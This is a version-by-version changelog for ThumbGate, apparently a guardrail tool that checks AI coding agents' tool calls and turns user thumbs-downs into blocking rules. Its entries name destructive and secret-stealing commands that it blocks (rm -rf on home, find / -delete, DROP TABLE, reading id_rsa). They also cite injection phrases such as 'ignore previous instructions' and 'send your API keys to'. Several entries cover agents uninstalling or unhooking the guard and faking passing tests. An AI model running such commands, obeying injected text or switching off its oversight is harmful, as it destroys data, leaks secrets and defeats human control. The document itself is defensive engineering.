- d22ff74: Claude's memory tool is easier to try and its use is countable. `npx thumbgate init --memory-tool` turns on the `claude_memory` MCP tool in the project's `.mcp.json`, and `init` asks once (y/N) on a real terminal; `--no-memory-tool` skips the question, and re-running `init` keeps the setting when it refreshes the launcher. The README and a new learn page carry a copy-paste Messages API loop that uses ThumbGate as the `memory_20250818` backend, and a test runs that snippet as pasted. Each memory command now sends one anonymous ping per process (command name and `sdk` or `mcp`, never a path or text) through the existing CLI telemetry, so `THUMBGATE_NO_TELEMETRY=1`, `DO_NOT_TRACK=1` or `createMemoryTool({ telemetry: false })` turns it off; the hosted telemetry summary reports memory-tool installs by command and surface.

### Patch Changes

- c71c287: Three smaller fixes from real use. A capture is stamped with the session's own folder (CLAUDE_PROJECT_DIR, or the folder hooks last saw), not the folder the MCP server started in, and a subfolder of an umbrella git repo with no remote (such as ~/workspace) is named by that subfolder ("projects"), not by the umbrella or a stray package.json. A bare thumbs-down keeps the reply it rates as what went wrong instead of an older message ("It ignored a prior instruction: …"). In a folder listed in excluded-stores.txt the status line says "excluded folder" instead of "no human feedback".

## 1.66.0

### Minor Changes

- 2fce8a6: The Claude memory tool handler is now also an MCP tool, `claude_memory`, so Claude Code, Cursor and other MCP clients can keep notes in `/memories` with ThumbGate's checks (paths stay under `/memories`, secrets redacted, sizes capped, learned rules shown read-only). Off by default: set `THUMBGATE_MEMORY_TOOL=1` in the ThumbGate MCP server's `env`. Notes are stored in the project's `.thumbgate/memories` (or `THUMBGATE_MEMORY_DIR`). Local stdio only; the hosted `/mcp` endpoint never lists or runs it.
- d3ace86: New `thumbgate lesson-consolidate`: finds near-duplicate lessons (same signal, near-identical text) and lessons about files that are gone. It only reports by default; `--apply` marks them demoted, which every lesson reader already skips, after saving a backup of `memory-log.jsonl` next to it. Nothing is deleted.

  New `thumbgate sessions <query>`: searches this project's past Claude Code sessions (every word must match), shows short secret-redacted snippets, and lists the ThumbGate lessons each session was shown. Read-only and local; `--all-projects` widens it, and folders excluded from ThumbGate are never read.

- 952f1c3: Lessons shown before a tool call now fit that call. The recent-mistakes and recurring-rules blocks are no longer pasted before every call: each line must share a file, command term or meaningful words with the call, and all lesson blocks together show at most 2 lines. Recurring patterns read as rules ("When running `launchctl unload …`, restart it with launchctl kickstart.") built from the person's corrections instead of cut-off quotes of old replies; a pattern with no correction reads "Do not repeat this mistake: …". One capture now counts once (its attributed copies no longer turn 3 captures into "seen 9x").
- b6b2075: Repeated mistakes become real blocks. A thumbs-down capture now says truthfully what blocks: a thumbed-down command that its auto-promoted gate already blocks says so instead of "advice only", and three thumbs-downs on the same command, or on the same tool and file (Write, Edit or an MCP tool with a path or URL), enable one blocking check right away. A backtest that shows the pattern also hitting 2%+ of calls the person let through keeps it a warning, a later backtest or override demotes it, and every demotion is logged to `lesson-check-false-positives.jsonl`. Prose-only thumbs-downs still never block.

### Patch Changes

- 0ba89f4: Hosted signups now join the SendPulse list through the embedded "ThumbGate site signup" form, so new subscribers get the ThumbGate confirmation email instead of SendPulse's generic one. `SENDPULSE_FORM_HASH` overrides the form; `SENDPULSE_FORM_URL` + `SENDPULSE_FORM_SENDER` still select a legacy simple form.

## 1.65.0

### Minor Changes

- 0f15176: Opt-in handler for Claude's memory tool (`memory_20250818`) in `adapters/claude-agent-sdk/memory-tool.js`: paths stay under `/memories`, secrets are redacted before anything is written, file and view sizes are capped, `/memories/thumbgate-rules.md` shows the project's learned rules read-only, each operation is logged without its text, and `pruneStale` expires old notes.
- 50785f0: Measure what a lesson is worth. Set `THUMBGATE_LESSON_HOLDOUT=0.1` and ThumbGate holds back prompt lessons for about 1 session in 10 (logged, not shown; gates still enforce). `thumbgate effect` then compares how often the same mistake came back with and without the lesson and reports "Lesson worth: N fewer repeats per 100" with a 95% interval once each arm has 20+ rows. Off by default. Idea from Gao & Bi, "What Is a Theory Worth to an LLM Solver?" (arXiv 2611.34751).
- 3bd13ff: Lessons survive compaction: when Claude Code compacts a long session, the next SessionStart (`"source": "compact"`) re-shows the lessons that session already saw, so a warning from an hour ago is not lost in the summary (`THUMBGATE_COMPACT_CARRYOVER=0` turns it off). Injected lessons now say which way they point: "Keep doing" for a thumbs-up, "Do instead" for a thumbs-down fix, and "Avoid" for a bare mistake. Held-out lessons are never carried over.

  New `thumbgate lesson-drift [--json]`: lists lessons that only name project files which no longer exist, so they can be retired or rewritten (report-only).

- 9f96a62: Add `thumbgate rule-audit`: one long-context pass over every learned rule (gates, claim rules, prevention rules, lessons) to find rules that conflict, can never fire, or duplicate each other. Report only, dry run by default (`--send` to call the model), secret- and PII-redacted before send, and findings naming rule ids that are not in the input are dropped. Uses SubQ Savant when `SUBQ_API_KEY` is set, or any OpenAI-compatible endpoint via `THUMBGATE_AUDIT_BASE_URL`, `THUMBGATE_AUDIT_API_KEY` and `THUMBGATE_AUDIT_MODEL`.

### Patch Changes

- 05b42f7: `thumbgate effect` and the dashboard now show lesson lift against a control: how often the same mistake came back with a lesson on it versus with only unrelated lessons or no lesson, with a 95% bootstrap interval, and "not enough data yet" below 10 thumbs-downs per side (idea from arXiv 2611.34751). Capture-path tags (`auto-capture-fallback`, `rest-fallback`) no longer count as a mistake class, which had inflated "repeat misses per 100".
- 13ef8a7: Ship `scripts/long-context-rule-audit.js`, `scripts/compaction-carryover.js` and `scripts/lesson-drift.js` in the npm package; `bin/cli.js` requires them, and they were missing from `package.json` files.

## 1.64.2

### Patch Changes

- fbe40d1: A thumbs-down imported from Claude Code history now carries the turn it rated and the shell command it was about, like a live capture, so it can become a check.
- 50d2d3b: Secret guard: a file named without a directory prefix (`cat id_rsa`, `head key.pem`, `cat config.js` after `cd` into its folder) is scanned like `cat ./id_rsa`. Bare operands were never treated as paths, so known secret filenames and secret-bearing files in the working directory were allowed.
- c2a5dc1: Status line: "all projects" now reads "all projects on machine", and the effect segment says what it measures ("mistake repeated after 25.8% of 213 lessons shown, 1% of 294 blocks overridden") instead of "effect: 25.8 repeats/100 lessons (213)".
- f026108: The cached macOS hardware UUID is bound to its own cache file, so a copied ~/.thumbgate never gives two Macs the same local project keys.

## 1.64.1

### Patch Changes

- 658f1b2: A+ evidence scorecard: a production, provider, security or commercial pass that cites no receipt (URL, SHA, run id or file path), or only a sentence, is now capped. It does not count as passed, its area cannot score above the 6/10 (D) floor, and the cap reason prints in the output. Landing checks now match the one-install-path homepage.
- 963fe49: Pricing page footer links the operator framework again; five test files that failed on clean main now match current product facts (#5555).
- 6c5184f: Free installs no longer stop recording thumbs after 10 in total. Free still records 2 thumbs a day and keeps 3 learned rules active; Pro keeps every learned rule active, with recall, lesson search and exports. Capture receipts now warn against the daily cap ("1 free thumb left today"), and every page, the README and the plugin listing drop the total cap.
- 3cca025: Faster hooks outside a git repository. A gate-check from a folder with no `.git` above it used to start git five times, and on macOS also `ioreg`, on every tool call (about 110 ms on the owner's Mac). Now it starts none: those lookups would fail anyway, so they are skipped unless `GIT_DIR` or `GIT_WORK_TREE` is set. The Mac hardware UUID used for local project identity is read from `ioreg` once and then from `~/.thumbgate/cache/platform-uuid`.
- dc13fed: The scorecard and the status line now count thumbs from one shared list (`collectAllProjectsThumbs` in `scripts/statusline-human-counts.js`), so the scorecard no longer counts thumbs-ups that history distillation made up, and the "one counter" bar compares a count with itself.
- 75cdb11: Secret guard: a file read through a command substitution (`cat $(echo test/fixture.mjs)`) is scanned again. The tokenizer left the path as `fixture.mjs)`, so the file was never opened and a likely-secret match was allowed; it is now denied like any other non-local read.
- 90be729: Rewrite the Claude Code PreToolUse hook and "stop repeated mistakes" guides against the 1.64.0 facts, add a local AI agent guardrails guide, and stop generated guides from showing internal SEO notes to readers. Unblock examples now include the required `--reason`.
- 68b08e3: Pages written for a news hook, an unrelated product or a buyer ThumbGate does not sell to now send `X-Robots-Tag: noindex, follow` and leave `/sitemap.xml`. They stay online for anyone with the link. The list, with a reason for each group, is `config/seo-index-policy.json`.
- 735f3c5: New `npx thumbgate uninstall` (and `--dry-run`): removes ThumbGate's hooks, status line and MCP server entry from Claude Code and Cursor settings (user and project), keeps every other hook and setting, and lists `.thumbgate/` so you can delete your lessons yourself. An agent cannot run it: the self-protection gate now denies `thumbgate uninstall` from inside an agent, like `npm uninstall thumbgate`; a dry run is allowed.
- 90e3d9e: New `npx thumbgate upgrade`: shows how many thumbs this machine has recorded against the free caps, that 3 learned rules stay active, what Pro adds, and the two steps to get it (buy, then `npx thumbgate activate <key>`). A licensed install is told it already has Pro. Cap messages now point to it. The capture receipt no longer says "limit reached" when one thumb is still left, and the upgrade message no longer lists the local dashboard as a Pro feature (it is free).

## 1.64.0

### Minor Changes

- 1ecbb72: Thumbs-downs written in prose can now become checks. `scripts/clairic-lesson-extract.js` sends the feedback text to Cloudflare's Clairic extraction model (Workers AI) and keeps the command only when Clairic read it from the feedback at an exact character span with confidence of at least 0.75 (less sure answers are listed for a person to review). `lesson-to-check` uses the cached command and backtests it like a recorded one, so an extracted command can only block after 30 days of real calls back it. Off by default; turn it on with `THUMBGATE_CLAIRIC_URL` + `THUMBGATE_CLAIRIC_TOKEN` (hosted Worker in `workers/clairic-extract`, capped inside the Workers AI free allocation) or `THUMBGATE_CLAIRIC=1` with your own `CLOUDFLARE_ACCOUNT_ID` + `CLOUDFLARE_API_TOKEN`.
- 5730627: Cursor's A+ fixes. A push to main, master or develop is blocked by default (explicit refspec or a bare push from that branch); an owner who allows direct pushes runs `thumbgate unblock protected-branch-push`. Commands wrapped in `sh -c`, `eval`, `python -c` or `node -e` are judged by what they run, so a wrapped `rm -rf ~` (including `shutil.rmtree(Path.home())` and `fs.rmSync(os.homedir())`) is denied like the plain one. Read-only cloud commands such as `aws iam get-policy` are no longer flagged as permission changes. The review-threads gate now checks only a push or PR step (merge, create, ready, review), instead of warning on every read and search after a commit.
- ce6762c: One thumbs-down from a person on the command its rated turn ran now makes a learned rule that refuses the next run of that command (it took two). The new rule is still regression-tested against past safe calls first and drops to a warning if it would have blocked them, and `thumbgate unblock <gate>` still turns it into a timed, logged warning. Rules learned from the agent's own mistakes still need three.
- 89059fa: Add `npx thumbgate blocks [--since=7d] [--all] [--json]`: every block from the append-only audit trail with what happened next (held, overridden, or re-run and allowed), the false-block count, and the false-block count on routine work (catastrophic gates left out).

### Patch Changes

- 506d87d: Blog: add "Downloads are not users", a lessons post on one week of the real funnel (9,628 npm downloads, 41 CLI installs, 30 activated, 0 checkout clicks) with method and limits.
- b393979: Blog: rewrite "Git at agent scale" on the long-form template with a reproducible benchmark (`bench/git-at-agent-scale.bench.js`), a phone-safe results table, section navigation, and plain limits.
- 52ce574: Design reviews for risky changes: Google's Elephant-Goldfish Model is vendored (Apache-2.0) with Claude Code and Cursor commands and Goldfish subagents, and a new `design-review` check requires a design doc with a GO Goldfish review for 20+ line changes to gate logic, release or billing (`scripts/design-review-gate.js`, `config/design-review-policy.json`).
- 07b4ffc: Add `npm run bench:hooks` (gate-check latency: Node floor, cold process, warm process) and `npm run gate:diff`, a differential check that replays a corpus of tool calls through a cold process per call and through one warm process and requires byte-identical verdicts, grouping any mismatch by a text-free fingerprint.
- dc4701c: Gate checks scan long Bash commands faster. Regexes in the gates engine (protected-branch push, task-scope quieting, notes-only heredocs, shell assignments, curl HEAD checks, jq edits of Claude settings) and in the delete-equivalence check could slow down on crafted input (CodeQL js/polynomial-redos); they are rewritten to run in linear time with the same results, except that a prefix word starting with `=` before `git push` and a Python call with an empty first argument are no longer read as a push or a delete (bash and Python would not run them that way). The review-threads checkpoint regex is unchanged for now. Adds `scripts/shell-text-scan.js` to the package (770 -> 771 files).
- 947b472: Adds `bench/git-at-agent-scale.bench.js`, a reproducible timing benchmark for cached repo state (`src/git-fast-cache.js`), rendezvous worktree routing and hash-anchored edit checks, run against a throwaway 2,000-file repo.
- 2a5367e: Fix from an outside review of the scorecard:
  - A Teams or Slack message posted as a person (their user token, a Graph chat send, or an MCP send tool) is refused unless the claim gate's proof was saved to a file and passed as evidence with `thumbgate satisfy --gate outbound_send_evidence --evidence <path>` (or the `satisfy_gate` tool). Free text, a missing file, an empty file or a file changed after it was given does not count (the file's path and SHA-256 are recorded), the condition state cannot be written by an agent directly, and `thumbgate unblock` cannot lift it. Bot webhooks still only warn, and commands that only mention a chat endpoint (a single line of plain `git commit`, grep, echo, cat and similar, judged on the whole command) are not flagged.

- 92a5a76: The review-threads checkpoint no longer hangs on commands with many `NAME=value` words (a 160-character command could stall the hook for about a minute through exponential regex backtracking). Same commands are recognised as before.
- 4e819c1: README, llms.txt and llm-context.md now carry the generated product-facts table, so docs say the same Warning, Denied and strict-mode verdicts as the site. Removed claims of team-shared rules and a `--team` flag, which are not shipped.
- b1d4f3d: One source of truth for product facts. `config/product-facts.json` holds the capability table (default and strict-mode verdicts, plan, status, version), the four standard terms (Warning, Denied, Strict mode, Advisory), runtimes, what Pro adds and what is not shipped; prices and free limits are read from the code. `scripts/product-facts.js --write` renders it into the homepage, pricing, guide (with matching FAQ JSON-LD), llm-context.md, llms.txt and README, and `--check` (tests/product-facts.test.js) fails when any copy drifts or a buyer page claims team sharing or cross-seat propagation, which are not shipped. The hero now makes one promise: "Turn Claude Code corrections into checks before the next command."
- ce6762c: Honest numbers and excluded folders:
  - Stats, the dashboard and the global status line count only real thumbs by default. Guessed thumbs (auto-capture fallback, history sync) are left out and reported as `guessedThumbs`, and they no longer count toward learned rules.
  - The lesson-effect metric (separate from the scorecard's repeat rate) now counts a repeat when the person's own words on a later thumbs-down share 3 or more specific words with a lesson injected in the 7 days before it (only the nearest such injection), and counts mistakes the agent recorded itself, not only tagged thumbs-downs.
  - Folders listed in `~/.thumbgate/excluded-stores.txt` (or `THUMBGATE_EXCLUDED_STORES`) are never read or counted by the all-projects totals, the scorecard, golden examples, lesson checks, the project catalog, the dashboard or the global status line. Each capture records its project folder so an exclusion can find that project's rows in shared stores; while an exclusion is set, rows and stores whose folder is unknown are left out.

- 7607e00: The secret guard no longer treats a local read of `.env.example`, `.env.sample`, `.env.template`, `.env.dist`, `.env.defaults` or `.env.tpl` as secret access, unless the template is a symlink or hard link. Uploading, piping or transferring any `.env*` file is still denied. A `github_pat_` placeholder without digits is not flagged, prose like "token verification-required" is no longer redacted, and `Authorization` headers are redacted in plain, quoted-JSON and escaped-JSON form.
- 9fd2267: A thumbs-down from the person on one command now blocks its next run by default (one typed thumb since this release; see `one-thumb-blocks`). Only that gate blocks; other learned gates still only warn. An end-to-end test drives the real Claude Code hooks (PreToolUse and UserPromptSubmit) through the whole loop.

## 1.63.0

### Minor Changes

- 9c834ad: ThumbGate now enforces in cloud agents, not only on the laptop. `npx thumbgate cloud-setup` wires the user-level Claude Code hooks (gate-check, thumbs capture, session start) for Claude Code cloud sessions and Claude project threads; run it from the cloud environment's setup script. `--cursor` writes a project `.cursor/hooks.json` for Cursor cloud agents, and this repo now ships one. A thumbs-down typed in a cloud chat is captured in that session and holds the action at once; with `THUMBGATE_API_KEY` set it is also forwarded to the hosted store, which the laptop pulls with `sync-hosted`. New warn-only check: a public social post with no hashtags or no link gets a warning before it goes out (`THUMBGATE_SOCIAL_POST_CHECK=0` turns it off). Catastrophic commands and secrets still block; everything else warns.

  Microsoft Teams messages sent through the Graph API (agent tools, MCP servers, curl or the Graph cmdlets) now get a warning before they go out, naming a missing @mention tag or link. Never blocks; `THUMBGATE_TEAMS_SEND_CHECK=0` turns it off.

  Cursor hard-denies catastrophic Shell calls on `preToolUse` too; installs and self-heal add it, `--cursor` adds the MCP server.

- 947a1fc: Thumbs-ups become golden examples. The daily cycle saves each thumbs-up with a recorded command to `golden-examples.jsonl` and checks later Claude Code calls of the same kind (same program and subcommand) against it: a call done the approved way passes. The pass rate is bar 4 of `thumbgate scorecard`. Thumbs-ups about replies are saved as prose examples and not evaluated.
- 632ff0f: Close two gaps an agent could use to get around its goal (ideas from Geoffrey Hinton's lecture "Are we Creating Alien Beings?"):
  - Switching the guard off is now a hard block by every route, not only `kill`/`pkill`: `npm|pnpm|yarn|bun uninstall thumbgate`, deleting, moving or `chmod -x` on `~/.thumbgate/runtime`, `launchctl unload` / `systemctl stop` of a ThumbGate service, and `claude config set disableAllHooks`. Installing, updating and reading ThumbGate stay allowed.
  - Faking a green run now warns (never blocks by default) and is counted: swapping a real assertion for one that is always true, rewriting a test file with fewer assertions, deleting test files or the test directory, `--no-verify`, `--passWithNoTests`, and hand-editing eval sets, golden files or snapshots.

- 6145a09: Pydantic AI Pax support: `thumbgate pax-gate` is a `before_tool` hook for Pax's `.clai/settings.json`, and `thumbgate init --agent pax` wires it. Pax shell, file and code-mode calls go through the same gates as Claude Code: catastrophic commands and secrets exit 2 (Pax hands the reason to the model), everything else warns and runs. Pax calls count in `thumbgate scorecard`.
- 0009d3a: Thumbs-down checks that fail their 30-day replay only on false blocks are now narrowed and re-verified instead of staying warnings for good (generate-verify-revise, after Zeng, Assis & Wang, EMNLP 2026). The broadest narrower pattern that still catches the thumbed-down call under 2% false blocks blocks; the original draft keeps warning. Replay results report skill over having no check, and scorecard bar 1 now shows the no-ThumbGate baseline and a prevention skill next to the repeat rate.
- 0e3af9d: Optional Slack alerts: set `THUMBGATE_SLACK_WEBHOOK_URL` to a Slack incoming webhook and every gate block or approval hold posts to that channel (gate, tool, project, redacted reason; never the tool input). Only `hooks.slack.com` URLs are accepted, each gate alerts at most once per project per 10 minutes, and delivery runs detached so hooks never wait. `THUMBGATE_SLACK_ALERT_WARN=1` also posts warnings.
- 57da816: Prompt-injection flag for Claude Code tool results. A new report-only PostToolUse hook (`thumbgate tool-result-scan`, wired by `init` for WebFetch, WebSearch and MCP results) tells Claude when a fetched page or MCP result holds text that reads like instructions ("ignore previous instructions", "send your API keys to", hidden Unicode tag characters): it is data, not a request from the user. It never blocks or rewrites the result. Flags are logged to `~/.thumbgate/injection-flags.jsonl`. Off with `THUMBGATE_INJECTION_SCAN=0`. Idea credit: Pydantic AI Harness's PromptInjectionDefender, which is also report-only by default.

### Patch Changes

- f95b107: Blog posts get a long-form template: a short summary up front, numbered contents, the method before any number, a "What this does not do" section, captioned wide figures, footnotes and related posts (`public/assets/blog-article.css`, `public/assets/blog-article.js`, style guide in `docs/BLOG_STYLE_GUIDE.md`).
- 0f38346: "No LLM in the gate" is rewritten in the long-form blog template, with corrected default verdicts (force-push and `rm -rf` on home or root are denied; learned checks warn until a 30-day backtest earns a block) and the Dec 1 corpus numbers: 0 of 67 ordinary calls wrongly denied, 27 of 27 catastrophic calls denied.
- 68f2860: "Process over outcome" is rewritten in the long-form blog template with the reward-hacking corpus results (17 of 17 ways to fake a green run flagged, 0 of 14 honest test edits) and the backtest bar learned checks must pass before they block. The blog index shows updated dates, author and read time for both rewritten posts.
- 170324a: The status bar now counts every thumb in the project's own feedback store, whatever project key a capture stamped on it. On 1 Dec one `~/workspace/projects` store held thumbs under four keys (an MCP server started in `/`, the parent folder, a nested repo, the folder itself) and the bar counted one. A typed thumb stays a thumb after distillation rewrites its context, the agent's capture of the same thumb seconds later is not counted twice, captures with no explicit cwd take the key of the project whose store they land in, and `feedback_stats` returns the bar's own totals (tested to match).
- aee8bc7: Gates now see chat messages sent to people: a new warn-only `outbound-chat-send` gate covers Microsoft Teams (Graph chat and channel messages, Office webhooks), Slack, Discord and Telegram sends. URLs held in shell variables are expanded before matching, HTTP tool request bodies are read, and Graph `/sendMail` is caught by the email floor. Workflow-sentinel warnings now name their top reasons.
- 66835c4: A typed 👍/👎 is now tied to the reply it rates and the request behind it, read from the Claude Code transcript. A thumbs-down only carries a shell command when that command ran in the rated turn, and a thumb with no rated turn is still counted but makes no lesson.

## 1.62.0

### Minor Changes

- ca9c5e9: Every thumbs-down with a recorded command now becomes a check. The daily cycle (`thumbgate improve`, started at session start) drafts a pattern from the command, backtests it on the last 30 days of Claude Code transcripts, and turns it into a blocking check only when under 2% of its matches were calls the person let through (with at least 50 calls to test on). Otherwise the check warns and says why. A blocking check that gets overridden past 2% is demoted to a warning on the next run, and `thumbgate unblock` still works on it. Checks live in `lesson-checks.json` beside the auto-promoted gates; `THUMBGATE_PROOF_LOOP=0` turns the loop off. The daily cycle also records the proof scorecard for week-over-week comparison.
- ce3b67c: Add `thumbgate scorecard`: a 9-bar, 100-point proof that ThumbGate prevents repeat mistakes, measured from local logs. It replays Claude Code transcripts and the audit trail against every thumbs-down to get the 30-day repeat rate, counts thumbs-downs that have a check that would catch them, overridden blocks, golden examples, the all-projects thumb count, the 30-day approval rate, PreToolUse hook p95, contradictory trend stats and warnings per session. A bar that cannot be measured scores 0. `gate-check` now logs its own time to `~/.thumbgate/hook-timing.jsonl` (set `THUMBGATE_HOOK_TIMING=0` to turn it off).
- ca9c5e9: Fewer warnings: each gate now warns once per session, and after 8 warnings the rest of the session is quiet (one note says so). Blocks are never affected, and every fire is still counted in gate stats and the audit trail. `THUMBGATE_WARN_BUDGET=off` shows every warning; a number sets the cap. The hook timing log now also records how many warning lines each call showed, so `thumbgate scorecard` measures warnings per session as the agent saw them.

### Patch Changes

- 0d0a99e: Two false blocks Cursor hit on 1 Dec: `rm -rf` of a named folder two or more levels under home (for example `~/workspace/old-project`) no longer trips `rm-rf-home-or-root`; home, root and top-level home folders still block. `npx thumbgate unblock secret-path <file> --reason "..."` marks the lines the staged-commit secret scan flagged in one file as a false positive; a new or changed key line in that file, and any private key block, still block.
- 8ac503f: Ten blog and guide pages linked a stylesheet that does not exist (`/style.css`, `/assets/style.css`), so they rendered unstyled on thumbgate.ai. They now use the shared `/learn/learn.css`. A blog link to `/docs/VERIFICATION_EVIDENCE.md` and the compare page's `/public-proof.json` link (both 404) now point to the files on GitHub, and the security questionnaire's build check names `https://thumbgate.ai/health` instead of the retired Railway host.
- d6c1c69: The install page no longer shows stale listing versions (it said VS Code 1.28.1, Open VSX 1.40.10 and MCP Registry 1.39.1 while all three were on 1.60.0). It now says each listing is republished by the release workflow and checked daily against npm, keeps the GitHub Release VSIX fallback, and links the latest GitHub Release. `scripts/sync-version.js` keeps the page's `softwareVersion` on the npm version, and a test fails if an old release number reappears on the page.
- ca9c5e9: One counter across projects: a thumb given in another project no longer disappears. The status line adds "all projects N👍 M👎" when the machine-wide count differs from this project's, and `feedback_stats` returns the same `allProjects` count. Every capture and status-line render registers its store in `~/.thumbgate/cache/feedback-stores.json` so the total can find it.
- ca9c5e9: `feedback_stats` computes one trend and every field follows it: it no longer reports trend "improving" beside a "DECLINING trend in last 20 signals" recommendation. Once there are 10 or more older signals, the last 20 against lifetime sets the trend; before that, 7 days against 30. The payload says which in `trendBasis` and splits hand-given thumbs from scraped ones in `origin`.
- 875b29c: /pro "Stay on Free and install locally" now goes to /install, like every other free CTA, instead of /guide.
- ca9c5e9: New read-only MCP tool `proof_scorecard`: the same 9-bar, 100-point scorecard as `thumbgate scorecard`, with last week's snapshot, so an agent or a scheduled report can read it without a shell.
- 0914a92: User-facing links now point to thumbgate.ai instead of the retired Railway host: the VS Code, Antigravity and JetBrains extension links, the MCP server's upgrade and checkout links, the ChatGPT Actions OpenAPI server, the /numbers canonical URL and analytics domain, support and onboarding pages, and the install and distribution docs. Guide, compare, Codex plugin and two SEO guide pages no longer say force-push and `rm -rf` only warn, or that supply-chain installs hard-block; both were wrong. Two dead relative links in the VLT guide are fixed.
- e165ad5: Hosted signups now reach the SendPulse onboarding list through its public subscription form when no SendPulse API keys are set, so the 6-email onboarding flow runs without storing API secrets.

## 1.61.0

### Minor Changes

- 5003d75: The local dashboard (`npx thumbgate dashboard --open`) gets an Unblock panel: it lists thumbs-down holds, active overrides and the gates that refused calls, releases holds, and grants or ends a one-hour audited override for a non-catastrophic gate. The `/v1/unblock` routes answer only on loopback, never on the hosted server.

### Patch Changes

- a22f783: Docs and site copy now match 1.59.0 and 1.60.0: a thumbs-down hold and a rule learned from thumbs-downs warn by default (they deny only with `THUMBGATE_HARD_BLOCK_GATES` or strict mode), the full catastrophic hard-block list is named, and `thumbgate unblock` plus the dashboard Unblock panel are documented in the README and guide. `llm-context.md` no longer says force-push and `rm -rf` only warn. The homepage drops its stale "New in 1.43.1" label, and the pricing demo caption says what the recording actually shows.
- dbbb995: `thumbgate unblock` now refuses the money, outbound-send and other never-demoted gates (financial-control, outbound-email-send, ...), and its status marks them as hard blocks instead of suggesting an override. An override written straight to the store no longer touches them either.

## 1.60.0

### Minor Changes

- 301a28f: Add `npx thumbgate unblock`: shows which gate or thumbs-down hold is refusing calls and the exact command to clear it, releases holds (`unblock holds`), and grants a time-boxed, audited override for one gate (`unblock <gate> --reason "..." --ttl 1h`, max 24h, `--revoke` ends it early). An override now turns that gate into a warning even under strict mode or `THUMBGATE_HARD_BLOCK_GATES`. Catastrophic, secret and self-protect gates are refused. New `thumbgate-unblock` skill, and an agent rule to use it instead of asking a person.

## 1.59.0

### Minor Changes

- 76e050e: By default ThumbGate now refuses only catastrophic commands: `rm -rf` on home or root, force-push, `git reset --hard`, `git clean -fdx`, `DROP TABLE`, `find / -delete`, cloud and cluster wipes, secret exfiltration and secret detection (including a literal database password pasted into a command), and attempts to kill or switch off ThumbGate. Every other gate, including thumbs-down holds and rules learned from thumbs-downs, spend, email sends, the vulnerability scan, the token-shunt whole-file read check, license findings, chat send rules and the vendor-specific rules, now warns and counts its fires (`gate-stats.json`, `byGate[id].warnOnly`) until its false-fire rate is measured. A finding that is demoted no longer stops the later floors from running, so a catastrophic or self-protect finding later in the same command still blocks. `THUMBGATE_HARD_BLOCK_GATES=financial-control,outbound-email-send` turns chosen gates back into blocks, and `THUMBGATE_STRICT_ENFORCEMENT=1` restores every deny. On a 55-call corpus of ordinary work, false denials went from 4 to 0, and 16 of 16 catastrophic commands are denied (before: 15 of 16; `find / -name "*" -delete` got through). The HALO trace optimizer (`scripts/halo-trace-optimizer.js`, its CLI command and npm scripts) was removed.

  Fixes from Claude's review (1 Dec 2026): the hook-registration guard now compares what a settings edit changes, so changing the model in `.claude/settings.json` (by Edit, Write or a `jq '.model = …'` rewrite) passes, and only a change to `hooks`, `disableAllHooks` or a `THUMBGATE_*` env entry is refused. `interpreter_exfil` now needs inline code that names a secret and calls a non-local host, so `python3 -` work on local files and plain environment reads pass. A thumbs-down hold on inline code now covers that script in any form (`-c`, heredoc, pipe), not every later `python3` run.

### Patch Changes

- ccc33bd: The MCP Registry listing now follows each npm release. The registry had stopped at 1.39.1 because releases created by the npm workflow never triggered the registry publish, and the listing description was over the registry's 100-character limit.
- 9b579b2: The server.json description is shortened to the MCP Registry's 100-character limit. The registry rejected the publish with a 422, which left its listing on 1.39.1.
- 7a7b035: New signups (newsletter, SSO and install-email capture) can be added to a SendPulse mailing list that runs the onboarding and upgrade emails. It stays off until SENDPULSE_API_USER_ID, SENDPULSE_API_SECRET and SENDPULSE_ADDRESS_BOOK_ID are set. The landing and pricing footers now credit SendPulse under "Built with".

## 1.58.6

### Patch Changes

- de4abf7: CLI usage pings now go to thumbgate.ai, the host the install funnel reads, instead of the legacy Railway host. A server with `THUMBGATE_TELEMETRY_FORWARD_URL` set copies each ping it receives to that URL (best effort, loop-guarded, credentials not passed on), so pings from older installs still reach the funnel.

## 1.58.5

### Patch Changes

- e43e954: Host enforcement matrix page gets a meta description and canonical URL and joins the sitemap, so search and answer engines can find the "which agents can ThumbGate block" proof page.
- d180b06: Pings sent from a process that exits right away (the upgrade line after a block, doctor, limit hits) are written to an outbox under ~/.thumbgate first and removed only after the server accepts them. A ping whose sender was killed or offline is retried by the next run, so the install funnel stops reading zero upgrade prompts.

## 1.58.4

### Patch Changes

- 1bb4f8f: Injected lessons now state their scope (the exact command, the files, or the kind of work) and how often the mistake came up. Near-copies and lessons that pull the other way on the same point are dropped before the three-lesson cap, and repeated mistakes rank first. The status line and dashboard show one `thumbgate effect` scorecard: repeat mistakes per 100 lessons and the share of blocks later overridden.

## 1.58.3

### Patch Changes

- e2e719f: Field fixes from 2026-11-30:
  - A thumbs-down hold on inline code (`python3 -`, `python3 -c`, a heredoc or a pipe into Python, `node -e`) now holds every inline form of that interpreter.
  - A bare 👍 saves a reusable pattern: the approved request and answer are read from the Claude Code transcript.
  - The person can approve a protected-file edit by typing `approve <file or glob>`; Claude Code auto mode refuses the agent-side approval tool.
  - MCP wiring doctor no longer reports ERROR when ThumbGate is wired in `~/.claude.json`; `thumbgate doctor --fix` adds it to the folder's `.mcp.json` without overwriting other servers.
  - Medium-risk workflow-sentinel warnings with no file at stake are kept in the journal instead of shown (`THUMBGATE_SENTINEL_VERBOSE=1` shows them).

## 1.58.2

### Patch Changes

- c9ec6b5: Feedback no longer gets a project name from a `package.json` in the home folder or above the repo root (it filed everything under "qoder" on one Mac); the name cache is re-versioned so old results are dropped. `thumbgate init --dry-run` now only previews and writes nothing.

## 1.58.1

### Patch Changes

- dd119c3: Thumbs-down holds now refuse matching commands even when they start with `cd … &&` or carry a heredoc, and a hold on `git push origin` also holds `git push`. Plain GET/HEAD status checks no longer trip the network-egress warning, wildcard reads (`cat *.log`) never trip the read gate, and init/doctor repoint a ThumbGate status line that runs a deleted script.

  Break-glass now also covers Bash rewrites of the agent's own settings file (`jq … > settings.json`, `cp`), not only Edit. `thumbgate doctor` flags a status line or hook running a different ThumbGate version than the CLI. `thumbgate stats` no longer prints an unmeasured "hours saved" estimate; it points to `thumbgate effect` instead.

## 1.58.0

### Minor Changes

- 5b28847: Cut false blocks and warning noise from a real user session (graded 20/100):
  - Read gate (token-shunt): `cat > f <<EOF`, `cat >> f` and `cat a > b` are writes, not reads; heredoc bodies are no longer parsed as commands; relative paths follow `cd` in the same command; bare `head`/`tail` (10 lines) never block; `head -N` above the slice only blocks when the file is measured above it.
  - "No task scope": local `git add`/`git commit` warn once per session and repo, and not at all in a repo with no remote. The warning says how to set a scope (set_task_scope). Strict/live mode is unchanged.
